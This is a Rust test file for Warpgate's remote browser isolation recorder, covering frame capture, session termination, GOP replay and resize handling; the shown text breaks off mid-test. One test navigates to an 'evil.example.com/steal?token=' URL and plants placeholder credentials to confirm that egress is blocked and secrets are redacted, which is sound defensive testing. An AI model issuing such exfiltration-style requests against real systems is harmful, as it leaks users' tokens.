use std::sync::{Arc, Mutex as StdMutex};
use std::time::Duration;

use async_trait::async_trait;
use sea_orm::{ColumnTrait, EntityTrait, QueryFilter};
use serde_json::json;
use tokio::sync::{Mutex, mpsc};
use tokio_util::sync::CancellationToken;
use uuid::Uuid;
use warpgate_common::auth::AuthStateUserInfo;
use warpgate_common::{
    GlobalParams, MaybeSecretRef, Protocol, RemoteBrowserBearerAuth, RemoteBrowserClipboardMode,
    RemoteBrowserEgressAuth, RemoteBrowserHttpAuth, RemoteBrowserSessionLimits,
    RemoteBrowserTransferPolicy, Secret, SecretRef, Target, TargetId, TargetOptions,
    TargetRemoteBrowserOptions, Tls, UserId, WarpgateConfig, WarpgateConfigStore,
};
use warpgate_common_http::auth::{FullUserAuthorization, RequestAuthorization};
use warpgate_core::recordings::{
    RbiIndexEntry, RecordingFile, RemoteBrowserRecordingItem, SessionRecordings,
};
use warpgate_core::{Services, TargetAuthorization};
use warpgate_db_entities::Parameters::{self, ConfigMigrationValues, set_config_migration_values};
use warpgate_db_entities::Recording::{self, RecordingKind};
use warpgate_rbi::{
    CURSOR_BINDING_NAME, CdpTransport, ChannelCdpPeer, ChannelCdpTransport,
    GuestFileTransferConnector, KeyEventType, MouseButtonKind, RbiClientManager, RbiClientMessage,
    RbiError, RbiManagerConfig, RbiSandboxInstance, RbiSandboxLauncher, RbiServerMessage,
    RbiSessionTimers, SessionMetadata, SessionRevokeReason,
};
use warpgate_rbi_broker::{
    AsyncByteStream, BrokerError, GuestFileTransferErrorCode, GuestFileTransferRequest,
    GuestFileTransferResponse, GuestMediaAuFrame, read_frame, write_frame,
};
use warpgate_web_clients_common::PostApprovalCheck;

const SAMPLE_IDR_AU: &[u8] = &[
    0x00, 0x00, 0x00, 0x01, 0x67, 0x42, 0xE0, 0x1F, // SPS
    0x00, 0x00, 0x00, 0x01, 0x68, 0xCE, 0x3C, 0x80, // PPS
    0x00, 0x00, 0x00, 0x01, 0x65, 0x88, 0x84, 0x00, // IDR
];
const SAMPLE_P_AU: &[u8] = &[0x00, 0x00, 0x01, 0x41, 0x9A, 0x22, 0x11, 0x01];
const SAMPLE_JPEG: &[u8] = &[0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10, b'J', b'F', b'I', b'F'];

fn allow_post_approval_check() -> PostApprovalCheck {
    Box::new(|| Box::pin(async { true }))
}

async fn make_services(recordings_enable: bool) -> (tempfile::TempDir, Services) {
    use sea_orm::{ActiveModelTrait, IntoActiveModel, Set};
    set_config_migration_values(ConfigMigrationValues::default());
    let dir = tempfile::tempdir().unwrap();
    let config_path = dir.path().join("warpgate.yaml");
    let db_path = dir.path().join("db.sqlite");
    let mut config = WarpgateConfig {
        store: WarpgateConfigStore::default(),
    };
    config.store.database_url = Secret::new(format!("sqlite://{}?mode=rwc", db_path.display()));
    let params = GlobalParams::new(config_path, false).unwrap();
    let services = Services::new(config, None, params).await.unwrap();

    let mut p = Parameters::Entity::get(&services.db)
        .await
        .unwrap()
        .into_active_model();
    p.recordings_enable = Set(recordings_enable);
    p.update(&services.db).await.unwrap();

    (dir, services)
}

fn make_full_user(user_id: UserId, username: &str) -> FullUserAuthorization {
    RequestAuthorization::UserToken {
        user_id,
        username: username.to_owned(),
    }
    .as_full_user()
    .unwrap()
}

fn make_rbi_target(name: &str, url: &str) -> Target {
    Target {
        id: TargetId(Uuid::new_v4()),
        name: name.to_owned(),
        description: String::new(),
        allow_roles: Vec::new(),
        options: TargetOptions::RemoteBrowser(TargetRemoteBrowserOptions {
            url: url.to_owned(),
            allowed_origins: Vec::new(),
            allow_private_egress: false,
            tls: Tls::default(),
            transfer_policy: RemoteBrowserTransferPolicy {
                clipboard: RemoteBrowserClipboardMode::Disabled,
                upload: false,
                download: false,
                print: false,
                ..Default::default()
            },
            session_limits: RemoteBrowserSessionLimits::default(),
            egress_auth: RemoteBrowserEgressAuth::default(),
        }),
        rate_limit_bytes_per_second: None,
        group_id: None,
        ticket_max_duration_seconds: None,
        ticket_requests_disabled: false,
        ticket_require_approval: false,
        require_approval: false,
        ticket_max_uses: None,
        provider: None,
    }
}

fn make_rbi_auth(user_id: UserId, username: &str, target: Target) -> TargetAuthorization {
    TargetAuthorization::new_for_test(
        AuthStateUserInfo {
            id: user_id,
            username: username.to_owned(),
        },
        target,
        Protocol::RemoteBrowser,
        None,
    )
}

struct RecordingMockLauncher {
    peers: Mutex<Vec<(Uuid, ChannelCdpPeer)>>,
    media_txs: StdMutex<Vec<(Uuid, mpsc::Sender<GuestMediaAuFrame>)>>,
    enable_h264: bool,
    connector: Option<Arc<dyn GuestFileTransferConnector>>,
}

impl RecordingMockLauncher {
    fn new(enable_h264: bool) -> Self {
        Self {
            peers: Mutex::new(Vec::new()),
            media_txs: StdMutex::new(Vec::new()),
            enable_h264,
            connector: None,
        }
    }

    fn with_connector(mut self, connector: Arc<dyn GuestFileTransferConnector>) -> Self {
        self.connector = Some(connector);
        self
    }

    async fn take_peer(&self, session_id: Uuid) -> ChannelCdpPeer {
        tokio::time::timeout(Duration::from_secs(5), async {
            loop {
                {
                    let mut peers = self.peers.lock().await;
                    if let Some(pos) = peers.iter().position(|(id, _)| *id == session_id) {
                        return peers.remove(pos).1;
                    }
                }
                tokio::time::sleep(Duration::from_millis(10)).await;
            }
        })
        .await
        .expect("timed out waiting for mock CDP peer")
    }

    async fn take_media_tx(&self, session_id: Uuid) -> mpsc::Sender<GuestMediaAuFrame> {
        tokio::time::timeout(Duration::from_secs(5), async {
            loop {
                {
                    let mut txs = self.media_txs.lock().unwrap();
                    if let Some(pos) = txs.iter().position(|(id, _)| *id == session_id) {
                        return txs.remove(pos).1;
                    }
                }
                tokio::time::sleep(Duration::from_millis(10)).await;
            }
        })
        .await
        .expect("timed out waiting for mock media_tx")
    }
}

#[async_trait]
impl RbiSandboxLauncher for RecordingMockLauncher {
    async fn launch(
        &self,
        session_id: Uuid,
        _options: &TargetRemoteBrowserOptions,
        _metadata: &SessionMetadata,
        _viewport: (u16, u16),
        _resolved_auth: warpgate_rbi::ResolvedEgressAuth,
    ) -> Result<RbiSandboxInstance, RbiError> {
        let (transport, peer) = ChannelCdpTransport::pair(128);
        let attach_evt = json!({
            "method": "Target.attachedToTarget",
            "params": {
                "sessionId": "page-rec-1",
                "targetInfo": {
                    "targetId": "target-rec-1",
                    "type": "page",
                    "url": "about:blank"
                }
            }
        })
        .to_string();
        let _ = peer.outbound_events.send(attach_evt).await;
        self.peers.lock().await.push((session_id, peer));

        let mut inst =
            RbiSandboxInstance::without_teardown(Arc::clone(&transport) as Arc<dyn CdpTransport>);
        if self.enable_h264 {
            let (tx, rx) = mpsc::channel(32);
            self.media_txs.lock().unwrap().push((session_id, tx));
            inst = inst.with_media_rx(Some(rx));
        }
        if let Some(conn) = &self.connector {
            inst = inst.with_file_transfer_connector(Some(Arc::clone(conn)));
        }
        Ok(inst)
    }

    async fn launch_cancellable_with_policy_sink(
        &self,
        session_id: Uuid,
        options: &TargetRemoteBrowserOptions,
        metadata: &SessionMetadata,
        viewport: (u16, u16),
        resolved_auth: warpgate_rbi::ResolvedEgressAuth,
        cancel: CancellationToken,
        _policy_event_sink: Option<warpgate_rbi::PolicyEventSink>,
    ) -> Result<RbiSandboxInstance, RbiError> {
        self.launch_cancellable(
            session_id,
            options,
            metadata,
            viewport,
            resolved_auth,
            cancel,
        )
        .await
    }
}

async fn wait_for_ended_recording(services: &Services) -> Recording::Model {
    tokio::time::timeout(Duration::from_secs(10), async {
        loop {
            if let Some(model) = Recording::Entity::find()
                .filter(Recording::Column::Kind.eq(RecordingKind::RemoteBrowser))
                .one(&services.db)
                .await
                .unwrap()
                && model.ended.is_some()
            {
                return model;
            }
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
    })
    .await
    .expect("timed out waiting for RemoteBrowser recording to end")
}

async fn read_recording_files(
    recordings: &SessionRecordings,
    model: &Recording::Model,
) -> (Vec<u8>, Vec<u8>) {
    let data_path = recordings
        .access(model, RecordingFile::NDJsonData)
        .await
        .unwrap()
        .local_path()
        .unwrap()
        .to_path_buf();
    let index_path = recordings
        .access(model, RecordingFile::Index)
        .await
        .unwrap()
        .local_path()
        .unwrap()
        .to_path_buf();
    (
        std::fs::read(data_path).unwrap(),
        std::fs::read(index_path).unwrap(),
    )
}

#[tokio::test]
async fn recording_disabled_by_default_creates_no_db_row() {
    let (_dir, services) = make_services(false).await;
    let launcher = Arc::new(RecordingMockLauncher::new(true));
    let manager = RbiClientManager::with_launcher(RbiManagerConfig::default(), launcher.clone());

    let user_id = UserId(Uuid::new_v4());
    let auth_user = make_full_user(user_id, "disabled-user");
    let target = make_rbi_target("app", "https://app.example.com/");

    let sid = manager
        .create_session(
            &services,
            make_rbi_auth(user_id, "disabled-user", target),
            None,
            None,
            Some((1280, 720)),
            allow_post_approval_check(),
        )
        .await
        .unwrap();

    let _peer = launcher.take_peer(sid.0).await;
    let session = manager.lookup_user_session(sid, &auth_user).await.unwrap();
    session.revoke(SessionRevokeReason::AdminRevoked).await;
    tokio::time::sleep(Duration::from_millis(150)).await;

    let rows = Recording::Entity::find().all(&services.db).await.unwrap();
    assert!(rows.is_empty(), "expected no recording row when disabled");
}

#[tokio::test]
async fn wrbi_v2_records_all_frames_pre_outbox_even_for_wrbi_v1_or_slow_viewer_and_redacts_secrets()
{
    let (_dir, services) = make_services(true).await;
    let launcher = Arc::new(RecordingMockLauncher::new(true));
    // Intentionally tiny client outbox to simulate severe viewer backpressure.
    let cfg = RbiManagerConfig {
        max_buffered_frames: 1,
        max_buffered_frame_bytes: 64,
        ..RbiManagerConfig::default()
    };
    let manager = RbiClientManager::with_launcher(cfg, launcher.clone());

    let user_id = UserId(Uuid::new_v4());
    let auth_user = make_full_user(user_id, "rec-user");
    let target = make_rbi_target(
        "corp-app",
        "https://alice:hunter2@app.example.com/start?token=URL_SECRET_0",
    );

    let sid = manager
        .create_session(
            &services,
            make_rbi_auth(user_id, "rec-user", target),
            None,
            None,
            Some((1280, 720)),
            allow_post_approval_check(),
        )
        .await
        .unwrap();

    let peer = launcher.take_peer(sid.0).await;
    let media_tx = launcher.take_media_tx(sid.0).await;
    let session = manager.lookup_user_session(sid, &auth_user).await.unwrap();

    // Viewer explicitly advertises NO WebCodecs (WRBI v1 only).
    session.send_input(RbiClientMessage::MediaCapabilities {
        h264_webcodecs: false,
    });

    // Wait briefly so Page target attaches and initial CDP commands run.
    tokio::time::sleep(Duration::from_millis(80)).await;

    // Emit 1 IDR + 3 P-frames on guest H.264 stream (recorder must capture all 4 pre-outbox).
    let frames: [(Vec<u8>, u32); 4] = [
        (SAMPLE_IDR_AU.to_vec(), 0),
        (SAMPLE_P_AU.to_vec(), 42),
        (SAMPLE_P_AU.to_vec(), 84),
        (SAMPLE_P_AU.to_vec(), 126),
    ];
    for (au, ts) in frames {
        media_tx
            .send(GuestMediaAuFrame {
                width: 1280,
                height: 720,
                timestamp_ms: ts,
                annex_b: au,
            })
            .await
            .unwrap();
    }

    // Emit top-level navigation containing userinfo, query string, and fragment.
    peer.outbound_events
        .send(
            json!({
                "method": "Page.frameNavigated",
                "sessionId": "page-rec-1",
                "params": {
                    "frame": {
                        "id": "main-frame-1",
                        "url": "https://alice:hunter2@app.example.com/oauth/cb?code=OAUTH_SECRET#access_token=JWT_SECRET"
                    }
                }
            })
            .to_string(),
        )
        .await
        .unwrap();

    // Send resize, mouse click, keystroke password, clipboard paste, blocked navigate, blocked Ctrl+C.
    session.send_input(RbiClientMessage::Resize {
        width: 1440,
        height: 900,
        device_pixel_ratio: None,
    });
    session.send_input(RbiClientMessage::MouseButton {
        x: 320.0,
        y: 240.0,
        button: MouseButtonKind::Left,
        pressed: true,
        click_count: 1,
        modifiers: 0,
    });
    session.send_input(RbiClientMessage::Key {
        event_type: KeyEventType::KeyDown,
        key: "SuperSecretPass!123".into(),
        code: "KeyS".into(),
        text: Some("SuperSecretPass!123".into()),
        windows_virtual_key_code: None,
        modifiers: 0,
    });
    session.send_input(RbiClientMessage::ClipboardPaste {
        text: "CLIPBOARD_SECRET_TOKEN".into(),
    });
    session.send_input(RbiClientMessage::Navigate {
        url: "https://evil.example.com/steal?token=NAV_BLOCK_SECRET".into(),
    });
    // Ctrl+C triggers TransferBlocked(Clipboard) because clipboard is Disabled.
    session.send_input(RbiClientMessage::Key {
        event_type: KeyEventType::KeyDown,
        key: "c".into(),
        code: "KeyC".into(),
        text: None,
        windows_virtual_key_code: None,
        modifiers: 2,
    });

    tokio::time::sleep(Duration::from_millis(150)).await;
    session.revoke(SessionRevokeReason::AdminRevoked).await;

    let model = wait_for_ended_recording(&services).await;
    assert_eq!(model.kind, RecordingKind::RemoteBrowser);

    let (data_bytes, index_bytes) = read_recording_files(&services.recordings, &model).await;
    let data_text = String::from_utf8(data_bytes.clone()).unwrap();
    let index_text = String::from_utf8(index_bytes).unwrap();

    for secret in [
        "alice",
        "hunter2",
        "URL_SECRET_0",
        "OAUTH_SECRET",
        "JWT_SECRET",
        "SuperSecretPass!123",
        "CLIPBOARD_SECRET_TOKEN",
        "NAV_BLOCK_SECRET",
    ] {
        assert!(
            !model.metadata.contains(secret)
                && !data_text.contains(secret)
                && !index_text.contains(secret),
            "secret `{secret}` leaked into recording!"
        );
    }

    let items: Vec<RemoteBrowserRecordingItem> = data_text
        .lines()
        .map(|l| serde_json::from_str(l).unwrap())
        .collect();
    let h264_count = items
        .iter()
        .filter(|i| matches!(i, RemoteBrowserRecordingItem::H264Frame { .. }))
        .count();
    assert_eq!(
        h264_count, 4,
        "expected all 4 WRBI v2 H.264 AUs recorded pre-outbox, got {h264_count}"
    );
    assert!(items.iter().any(|i| matches!(
        i,
        RemoteBrowserRecordingItem::Navigation { url, .. }
            if url == "https://app.example.com/oauth/cb"
    )));
    assert!(items.iter().any(|i| matches!(
        i,
        RemoteBrowserRecordingItem::PointerInput {
            x: 320,
            y: 240,
            buttons: 1,
            ..
        }
    )));
    assert!(items.iter().any(|i| matches!(
        i,
        RemoteBrowserRecordingItem::PolicyEvent { event, .. } if event == "egress_blocked"
    )));
    assert!(items.iter().any(|i| matches!(
        i,
        RemoteBrowserRecordingItem::PolicyEvent { event, .. } if event == "transfer_blocked"
    )));
    assert!(items.iter().any(|i| matches!(
        i,
        RemoteBrowserRecordingItem::PolicyEvent { event, detail, .. }
            if event == "session_revoked" && detail == "admin_revoked"
    )));

    let entries: Vec<RbiIndexEntry> = index_text
        .lines()
        .map(|l| serde_json::from_str(l).unwrap())
        .collect();
    let kf_offset = entries
        .iter()
        .find_map(|e| match e {
            RbiIndexEntry::Keyframe { offset, .. } => Some(*offset),
            _ => None,
        })
        .expect("missing H.264 keyframe index anchor");
    let kf_line = data_bytes[kf_offset..]
        .split(|b| *b == b'\n')
        .next()
        .unwrap();
    assert!(matches!(
        serde_json::from_slice::<RemoteBrowserRecordingItem>(kf_line).unwrap(),
        RemoteBrowserRecordingItem::H264Frame { keyframe: true, .. }
    ));
    assert!(matches!(entries.last(), Some(RbiIndexEntry::End { .. })));
}

#[tokio::test]
async fn wrbi_v1_jpeg_fallback_records_rate_capped_image_frames() {
    let (_dir, services) = make_services(true).await;
    let launcher = Arc::new(RecordingMockLauncher::new(false));
    let manager = RbiClientManager::with_launcher(RbiManagerConfig::default(), launcher.clone());

    let user_id = UserId(Uuid::new_v4());
    let auth_user = make_full_user(user_id, "v1-user");
    let target = make_rbi_target("v1-app", "https://v1.example.com/");

    let sid = manager
        .create_session(
            &services,
            make_rbi_auth(user_id, "v1-user", target),
            None,
            None,
            Some((1024, 768)),
            allow_post_approval_check(),
        )
        .await
        .unwrap();

    let peer = launcher.take_peer(sid.0).await;
    let session = manager.lookup_user_session(sid, &auth_user).await.unwrap();
    tokio::time::sleep(Duration::from_millis(80)).await;

    let b64 = data_encoding::BASE64.encode(SAMPLE_JPEG);
    // Burst 5 frames rapidly (<100ms): rate cap at 10 fps should retain only 1.
    for seq in 1..=5 {
        peer.outbound_events
            .send(
                json!({
                    "method": "Page.screencastFrame",
                    "sessionId": "page-rec-1",
                    "params": {
                        "data": b64,
                        "sessionId": seq,
                        "metadata": { "deviceWidth": 1024, "deviceHeight": 768 }
                    }
                })
                .to_string(),
            )
            .await
            .unwrap();
    }
    tokio::time::sleep(Duration::from_millis(140)).await;
    peer.outbound_events
        .send(
            json!({
                "method": "Page.screencastFrame",
                "sessionId": "page-rec-1",
                "params": {
                    "data": b64,
                    "sessionId": 6,
                    "metadata": { "deviceWidth": 1024, "deviceHeight": 768 }
                }
            })
            .to_string(),
        )
        .await
        .unwrap();
    tokio::time::sleep(Duration::from_millis(60)).await;
    session.revoke(SessionRevokeReason::AdminRevoked).await;

    let model = wait_for_ended_recording(&services).await;
    let (data_bytes, index_bytes) = read_recording_files(&services.recordings, &model).await;
    let items: Vec<RemoteBrowserRecordingItem> = String::from_utf8(data_bytes)
        .unwrap()
        .lines()
        .map(|l| serde_json::from_str(l).unwrap())
        .collect();
    let img_count = items
        .iter()
        .filter(|i| matches!(i, RemoteBrowserRecordingItem::ImageFrame { format, .. } if format == "jpeg"))
        .count();
    assert_eq!(
        img_count, 2,
        "expected 10 fps cap to retain 2 frames, got {img_count}"
    );

    let entries: Vec<RbiIndexEntry> = String::from_utf8(index_bytes)
        .unwrap()
        .lines()
        .map(|l| serde_json::from_str(l).unwrap())
        .collect();
    assert!(
        entries
            .iter()
            .any(|e| matches!(e, RbiIndexEntry::Keyframe { .. }))
    );
    assert!(matches!(entries.last(), Some(RbiIndexEntry::End { .. })));
}

#[tokio::test]
async fn termination_paths_timeout_crash_and_egress_auth_failed_finalize_recording() {
    // (a) max_duration timeout
    {
        let (_dir, services) = make_services(true).await;
        let launcher = Arc::new(RecordingMockLauncher::new(false));
        let cfg = RbiManagerConfig {
            timer_override: Some(RbiSessionTimers {
                max_duration: Some(Duration::from_millis(120)),
                idle_timeout: None,
            }),
            ..RbiManagerConfig::default()
        };
        let manager = RbiClientManager::with_launcher(cfg, launcher.clone());
        let user_id = UserId(Uuid::new_v4());
        let target = make_rbi_target("timeout-app", "https://timeout.example.com/");
        let sid = manager
            .create_session(
                &services,
                make_rbi_auth(user_id, "timeout-user", target),
                None,
                None,
                Some((800, 600)),
                allow_post_approval_check(),
            )
            .await
            .unwrap();
        let _peer = launcher.take_peer(sid.0).await;
        let model = wait_for_ended_recording(&services).await;
        let (data_bytes, _) = read_recording_files(&services.recordings, &model).await;
        let data_text = String::from_utf8(data_bytes).unwrap();
        assert!(data_text.contains("max_duration_exceeded"));
    }

    // (b) backend CDP EOF / crash
    {
        let (_dir, services) = make_services(true).await;
        let launcher = Arc::new(RecordingMockLauncher::new(false));
        let manager =
            RbiClientManager::with_launcher(RbiManagerConfig::default(), launcher.clone());
        let user_id = UserId(Uuid::new_v4());
        let target = make_rbi_target("crash-app", "https://crash.example.com/");
        let sid = manager
            .create_session(
                &services,
                make_rbi_auth(user_id, "crash-user", target),
                None,
                None,
                Some((800, 600)),
                allow_post_approval_check(),
            )
            .await
            .unwrap();
        let peer = launcher.take_peer(sid.0).await;
        tokio::time::sleep(Duration::from_millis(50)).await;
        drop(peer);
        let model = wait_for_ended_recording(&services).await;
        assert!(model.ended.is_some());
    }

    // (c) egress_auth_failed (missing secret backend reference)
    {
        let (_dir, services) = make_services(true).await;
        let launcher = Arc::new(RecordingMockLauncher::new(false));
        let manager = RbiClientManager::with_launcher(RbiManagerConfig::default(), launcher);
        let user_id = UserId(Uuid::new_v4());
        let mut target = make_rbi_target("auth-fail-app", "https://authfail.example.com/");
        if let TargetOptions::RemoteBrowser(opts) = &mut target.options {
            opts.egress_auth = RemoteBrowserEgressAuth {
                http: RemoteBrowserHttpAuth::Bearer(RemoteBrowserBearerAuth {
                    token: MaybeSecretRef::Reference(SecretRef {
                        backend: "nonexistent-backend".into(),
                        mount: "secret".into(),
                        path: "rbi".into(),
                        field: "token".into(),
                    }),
                }),
                client_certificate: None,
            };
        }
        let _sid = manager
            .create_session(
                &services,
                make_rbi_auth(user_id, "authfail-user", target),
                None,
                None,
                Some((800, 600)),
                allow_post_approval_check(),
            )
            .await
            .unwrap();
        let model = wait_for_ended_recording(&services).await;
        let (data_bytes, index_bytes) = read_recording_files(&services.recordings, &model).await;
        let data_text = String::from_utf8(data_bytes).unwrap();
        let index_text = String::from_utf8(index_bytes).unwrap();
        assert!(data_text.contains("egress_auth_failed"));
        assert!(data_text.contains("secret_resolution_failed"));
        assert!(index_text.contains("egress_auth_failed"));
    }
}

#[tokio::test]
async fn initial_gop_cache_replays_immediately_with_active_recorder() {
    let (_dir, services) = make_services(true).await;
    let launcher = Arc::new(RecordingMockLauncher::new(true));
    let manager = RbiClientManager::with_launcher(RbiManagerConfig::default(), launcher.clone());

    let user_id = UserId(Uuid::new_v4());
    let auth_user = make_full_user(user_id, "gop-user");
    let target = make_rbi_target("gop-app", "https://gop.example.com/");

    let sid = manager
        .create_session(
            &services,
            make_rbi_auth(user_id, "gop-user", target),
            None,
            None,
            Some((1280, 720)),
            allow_post_approval_check(),
        )
        .await
        .unwrap();

    let mut peer = launcher.take_peer(sid.0).await;
    let media_tx = launcher.take_media_tx(sid.0).await;
    let session = manager.lookup_user_session(sid, &auth_user).await.unwrap();

    // Wait briefly for primary target attach (well below 400ms screencast grace).
    tokio::time::sleep(Duration::from_millis(60)).await;

    // Guest emits IDR + 2 deltas while recorder is active and BEFORE viewer sends MediaCapabilities.
    media_tx
        .send(GuestMediaAuFrame {
            width: 1280,
            height: 720,
            timestamp_ms: 100,
            annex_b: SAMPLE_IDR_AU.to_vec(),
        })
        .await
        .unwrap();
    media_tx
        .send(GuestMediaAuFrame {
            width: 1280,
            height: 720,
            timestamp_ms: 133,
            annex_b: SAMPLE_P_AU.to_vec(),
        })
        .await
        .unwrap();
    media_tx
        .send(GuestMediaAuFrame {
            width: 1280,
            height: 720,
            timestamp_ms: 166,
            annex_b: SAMPLE_P_AU.to_vec(),
        })
        .await
        .unwrap();
    tokio::time::sleep(Duration::from_millis(40)).await;

    // Drain initial non-media messages before viewer announces WebCodecs capability.
    let _ = session.drain_buffer().await;

    // Viewer advertises h264_webcodecs=true: InitialGopCache must replay immediately at t=0
    // without waiting for another IDR keyframe.
    session.send_input(RbiClientMessage::MediaCapabilities {
        h264_webcodecs: true,
    });
    tokio::time::sleep(Duration::from_millis(60)).await;

    let replayed = session.drain_buffer().await;
    let h264_frames: Vec<(u32, bool)> = replayed
        .iter()
        .filter_map(|m| match m {
            RbiServerMessage::H264Frame {
                timestamp_ms,
                is_keyframe,
                ..
            } => Some((*timestamp_ms, *is_keyframe)),
            _ => None,
        })
        .collect();
    assert_eq!(
        h264_frames,
        vec![(100, true), (133, false), (166, false)],
        "expected immediate replay of cached GOP (IDR + 2 deltas) without waiting for next IDR"
    );

    // Confirm Page.startScreencast was never invoked during the 400ms grace window.
    let mut saw_start_screencast = false;
    while let Ok(cmd) = peer.inbound_commands.try_recv() {
        if cmd.contains("Page.startScreencast") {
            saw_start_screencast = true;
        }
    }
    assert!(
        !saw_start_screencast,
        "Page.startScreencast must not start when H.264 activates within 400ms grace"
    );

    session.revoke(SessionRevokeReason::AdminRevoked).await;
    let _ = wait_for_ended_recording(&services).await;
}

#[tokio::test]
async fn cursor_changed_never_evicts_h264_frames_or_freezes_gop() {
    let (_dir, services) = make_services(false).await;
    let launcher = Arc::new(RecordingMockLauncher::new(true));
    let cfg = RbiManagerConfig {
        max_buffered_frames: 2,
        ..RbiManagerConfig::default()
    };
    let manager = RbiClientManager::with_launcher(cfg, launcher.clone());

    let user_id = UserId(Uuid::new_v4());
    let auth_user = make_full_user(user_id, "cursor-user");
    let target = make_rbi_target("cursor-app", "https://cursor.example.com/");

    let sid = manager
        .create_session(
            &services,
            make_rbi_auth(user_id, "cursor-user", target),
            None,
            None,
            Some((1280, 720)),
            allow_post_approval_check(),
        )
        .await
        .unwrap();

    let peer = launcher.take_peer(sid.0).await;
    let media_tx = launcher.take_media_tx(sid.0).await;
    let session = manager.lookup_user_session(sid, &auth_user).await.unwrap();

    tokio::time::sleep(Duration::from_millis(50)).await;
    session.send_input(RbiClientMessage::MediaCapabilities {
        h264_webcodecs: true,
    });
    tokio::time::sleep(Duration::from_millis(40)).await;
    let _ = session.drain_buffer().await;

    // Fill the 2-frame outbox with IDR + P-frame 1.
    media_tx
        .send(GuestMediaAuFrame {
            width: 1280,
            height: 720,
            timestamp_ms: 10,
            annex_b: SAMPLE_IDR_AU.to_vec(),
        })
        .await
        .unwrap();
    media_tx
        .send(GuestMediaAuFrame {
            width: 1280,
            height: 720,
            timestamp_ms: 43,
            annex_b: SAMPLE_P_AU.to_vec(),
        })
        .await
        .unwrap();
    tokio::time::sleep(Duration::from_millis(40)).await;

    // Emit rapid CursorChanged events while outbox is full (2/2 frames).
    for cursor in ["pointer", "text"] {
        peer.outbound_events
            .send(
                json!({
                    "method": "Runtime.bindingCalled",
                    "sessionId": "page-rec-1",
                    "params": {
                        "name": CURSOR_BINDING_NAME,
                        "payload": cursor
                    }
                })
                .to_string(),
            )
            .await
            .unwrap();
    }
    tokio::time::sleep(Duration::from_millis(40)).await;

    // Drain outbox: BOTH H.264 frames must still be intact (not evicted by CursorChanged),
    // and dropped_frames must be 0.
    let batch1 = session.drain_buffer().await;
    let h264_ts1: Vec<u32> = batch1
        .iter()
        .filter_map(|m| match m {
            RbiServerMessage::H264Frame { timestamp_ms, .. } => Some(*timestamp_ms),
            _ => None,
        })
        .collect();
    assert_eq!(h264_ts1, vec![10, 43], "CursorChanged evicted H.264 frames");
    assert_eq!(
        session.dropped_frames(),
        0,
        "CursorChanged must not cause outbox frame drops"
    );

    // Send P-frame 2: GopShedder must NOT be frozen, so P-frame 2 is forwarded AND the
    // coalesced pending cursor ("text") is flushed now that outbox has space.
    media_tx
        .send(GuestMediaAuFrame {
            width: 1280,
            height: 720,
            timestamp_ms: 76,
            annex_b: SAMPLE_P_AU.to_vec(),
        })
        .await
        .unwrap();
    tokio::time::sleep(Duration::from_millis(40)).await;

    let batch2 = session.drain_buffer().await;
    assert!(
        batch2.iter().any(|m| matches!(
            m,
            RbiServerMessage::H264Frame {
                timestamp_ms: 76,
                is_keyframe: false,
                ..
            }
        )),
        "P-frame 2 was shed; GopShedder was falsely frozen by CursorChanged: {batch2:?}"
    );
    assert!(
        batch2
            .iter()
            .any(|m| matches!(m, RbiServerMessage::CursorChanged { cursor } if cursor == "text")),
        "expected pending cursor 'text' to flush once outbox freed: {batch2:?}"
    );

    session.revoke(SessionRevokeReason::AdminRevoked).await;
}

struct MockGuestResizeConnector {
    calls: Arc<StdMutex<Vec<(u16, u16)>>>,
    rpc_delay: Duration,
    fail_next: Arc<std::sync::atomic::AtomicBool>,
}

#[async_trait]
impl GuestFileTransferConnector for MockGuestResizeConnector {
    async fn open(&self) -> Result<Box<dyn AsyncByteStream>, BrokerError> {
        let (host_end, mut guest_end) = tokio::io::duplex(4096);
        let calls = Arc::clone(&self.calls);
        let delay = self.rpc_delay;
        let fail_next = Arc::clone(&self.fail_next);
        tokio::spawn(async move {
            if let Ok(Some(GuestFileTransferRequest::ResizeDisplay { width, height })) =
                read_frame(&mut guest_end).await
            {
                calls.lock().unwrap().push((width, height));
                if !delay.is_zero() {
                    tokio::time::sleep(delay).await;
                }
                let resp = if fail_next.swap(false, std::sync::atomic::Ordering::SeqCst) {
                    GuestFileTransferResponse::Error {
                        code: GuestFileTransferErrorCode::EncoderReconfigureFailed,
                        message: "simulated ffmpeg failure".to_owned(),
                    }
                } else {
                    GuestFileTransferResponse::DisplayResized { width, height }
                };
                let _ = write_frame(&mut guest_end, &resp).await;
            }
        });
        Ok(Box::new(host_end))
    }
}

#[tokio::test]
async fn nt_res_04_server_coalesces_resize_burst_and_stays_non_blocking() {
    let (_dir, services) = make_services(false).await;
    let resize_calls: Arc<StdMutex<Vec<(u16, u16)>>> = Arc::new(StdMutex::new(Vec::new()));
    let fail_next = Arc::new(std::sync::atomic::AtomicBool::new(false));
    let connector = Arc::new(MockGuestResizeConnector {
        calls: Arc::clone(&resize_calls),
        rpc_delay: Duration::from_millis(80),
        fail_next: Arc::clone(&fail_next),
    });
    let launcher = Arc::new(RecordingMockLauncher::new(true).with_connector(connector));
    let manager = RbiClientManager::with_launcher(RbiManagerConfig::default(), launcher.clone());

    let user_id = UserId(Uuid::new_v4());
    let auth_user = make_full_user(user_id, "coalesce-user");
    let target = make_rbi_target("coalesce-app", "https://coalesce.example.com/");

    let sid = manager
        .create_session_with_dpr(
            &services,
            make_rbi_auth(user_id, "coalesce-user", target),
            None,
            None,
            Some((960, 600)),
            Some(1.0),
            allow_post_approval_check(),
        )
        .await
        .unwrap();

    let _peer = launcher.take_peer(sid.0).await;
    let media_tx = launcher.take_media_tx(sid.0).await;
    let session = manager.lookup_user_session(sid, &auth_user).await.unwrap();

    // Transfer policy has upload=false, download=false -> SAS/handle must remain absent even though
    // `vsock:3131` connector is wired for ResizeDisplay.
    assert!(session.file_transfer_handle().await.is_none());

    tokio::time::sleep(Duration::from_millis(40)).await;
    session.send_input(RbiClientMessage::MediaCapabilities {
        h264_webcodecs: true,
    });
    media_tx
        .send(GuestMediaAuFrame {
            width: 960,
            height: 600,
            timestamp_ms: 10,
            annex_b: SAMPLE_IDR_AU.to_vec(),
        })
        .await
        .unwrap();
    tokio::time::sleep(Duration::from_millis(40)).await;
    let _ = session.drain_buffer().await;

    // Send burst of 50 rapid Resize messages within ~100ms, ending at 1600x900.
    for i in 0..50u16 {
        let w = 980 + i * 12;
        let h = 610 + i * 6;
        let (req_w, req_h) = if i == 49 { (1600, 900) } else { (w, h) };
        session.send_input(RbiClientMessage::Resize {
            width: req_w,
            height: req_h,
